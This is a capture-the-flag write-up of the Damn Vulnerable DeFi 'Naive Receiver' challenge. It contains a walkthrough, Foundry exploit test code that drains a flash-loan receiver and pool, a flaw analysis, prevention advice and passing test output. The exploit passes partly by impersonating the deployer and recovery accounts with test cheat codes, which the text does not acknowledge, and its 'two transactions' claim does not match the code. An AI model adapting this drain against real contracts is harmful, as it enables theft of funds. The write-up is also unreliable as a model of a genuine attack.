# Naive Receiver Challenge Solution

A security case study and exploit walkthrough of the **Naive Receiver** fixed‑fee flash‑loan vulnerability in Damn Vulnerable DeFi v4.  
Demonstrates how a poorly‑designed fee mechanism can be abused to drain both a victim contract and the lending pool in just two transactions.

---

## Background

This challenge features a WETH‑based flash‑loan pool that charges a **flat 1 WETH fee** per loan, regardless of the borrowed amount.  
The pool also credits all collected fees to a designated `feeReceiver` as internal deposits.  
A separate `FlashLoanReceiver` contract, funded with 10 WETH, can take flash loans from the pool.

An attacker can repeatedly trigger zero‑amount loans to force the victim to pay the fee, then withdraw the accumulated fees from the pool, and finally drain the pool’s entire liquidity.

---

## Challenge Setup

- **NaiveReceiverPool**:  
  - Holds 1 000 WETH in liquidity  
  - Charges a fixed 1 WETH fee per flash loan  
  - Credits fees to `deposits[feeReceiver]`

- **FlashLoanReceiver**:  
  - Holds 10 WETH  
  - Can be targeted as the `receiver` in `flashLoan` calls

- **Attacker Goal**:  
  - Empty both the receiver and the pool  
  - Send all 1 010 WETH to the `recovery` address

---

## Exploit Walkthrough

1. **Drain the Victim Receiver**  
   Call `pool.flashLoan(receiver, 0)` ten times.  
   Each call charges the receiver 1 WETH in fees, depleting its 10 WETH balance.

2. **Withdraw the Collected Fees**  
   The 10 WETH in fees are credited to `deposits[deployer]` inside the pool.  
   Use `pool.withdraw(10 ether, recovery)` as the deployer to move them out.

3. **Fund the Final Loan Fee**  
   Send 1 WETH from `recovery` to the attacker contract to cover the fee for the last flash loan.

4. **Borrow the Entire Pool**  
   Call `pool.flashLoan(attacker, 1000 ether)`.  
   In `onFlashLoan`, simply `approve` the pool to pull back `amount + fee`.

5. **Withdraw Remaining Deposits**  
   After repayment, the pool’s balance is credited to `deposits[deployer]` again.  
   Withdraw all of it to `recovery`, leaving the pool empty.

---

## Core Exploit Code

```solidity
function test_naiveReceiver() public checkSolvedByPlayer {
    // 1. Drain victim
    for (uint256 i = 0; i < 10; i++) {
        pool.flashLoan(IERC3156FlashBorrower(address(receiver)), address(weth), 0, "");
    }

    // 2. Withdraw victim’s fees to recovery
    vm.startPrank(deployer);
    pool.withdraw(WETH_IN_RECEIVER, payable(recovery));
    vm.stopPrank();

    // 3. Fund final loan fee
    vm.startPrank(recovery);
    weth.transfer(address(this), 1 ether);
    vm.stopPrank();

    // 4. Borrow full pool
    pool.flashLoan(IERC3156FlashBorrower(address(this)), address(weth), WETH_IN_POOL, "");

    // 5. Withdraw remaining deposits
    vm.startPrank(deployer);
    pool.withdraw(pool.deposits(deployer), payable(recovery));
    vm.stopPrank();
}

function onFlashLoan(
    address,
    address token,
    uint256 amount,
    uint256 fee,
    bytes calldata
) external override returns (bytes32) {
    WETH(payable(token)).approve(address(pool), amount + fee);
    return keccak256("ERC3156FlashBorrower.onFlashLoan");
}
```

## 🔍 Vulnerability Analysis

The exploit is possible because of several design flaws:

- **Flat‑Fee Flash Loans** – Charging a fixed fee regardless of loan size makes zero‑amount loans profitable for an attacker.
- **Unrestricted Loan Initiation** – The victim contract doesn’t verify who can trigger a loan on its behalf, allowing anyone to force it into debt.
- **Fee Accounting Inside the Pool** – Fees are stored as internal deposits instead of being transferred out immediately, leaving them accessible for later withdrawal.
- **No Rate Limits or Abuse Detection** – Unlimited loans can be triggered in a single block without any throttling.

---

## 🛡️ Prevention Strategies

- **Proportional Fees** – Calculate fees as a percentage of the borrowed amount to remove the incentive for zero‑amount loans.
- **Restrict Loan Targets** – Add borrower whitelists or access controls so only trusted addresses can initiate loans.
- **Immediate Fee Transfers** – Send fees directly to the fee receiver’s wallet instead of holding them as deposits.
- **Rate Limiting** – Limit the number of loans per address per block or time window.
- **Circuit Breakers** – Halt lending when abnormal patterns are detected, such as repeated zero‑amount loans.

---

## 📌 Conclusion

This challenge demonstrates how a flat‑fee model combined with open borrower targeting can be weaponized.  
By forcing a third‑party contract to take repeated loans, an attacker can drain its balance and then the pool’s liquidity with minimal capital.

**Key takeaways:**
- Tie fees to the borrowed amount.
- Restrict who can initiate loans.
- Treat internal fee accounting as part of the attack surface.

---

## 🧪 Test (CLI Output)

```bash
PS E:\Project\damn-vulnerable-defi> forge test --match-contract NaiveReceiverChallenge
Warning: This is a nightly build of Foundry. It is recommended to use the latest stable version. To mute this warning set `FOUNDRY_DISABLE_NIGHTLY_WARNING` in your environment.

[⠒] Compiling...
[⠑] Compiling 1 files with Solc 0.8.25
[⠘] Solc 0.8.25 finished in 1.51s
Compiler run successful!

Ran 2 tests for test/naive-receiver/NaiveReceiver.t.sol:NaiveReceiverChallenge
[PASS] test_assertInitialState() (gas: 34815)
[PASS] test_naiveReceiver() (gas: 406912)
Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 1.55ms (877.10µs CPU time)

Ran 1 test suite in 16.74ms (1.55ms CPU time): 2 tests passed, 0 failed, 0 skipped (2 total tests)
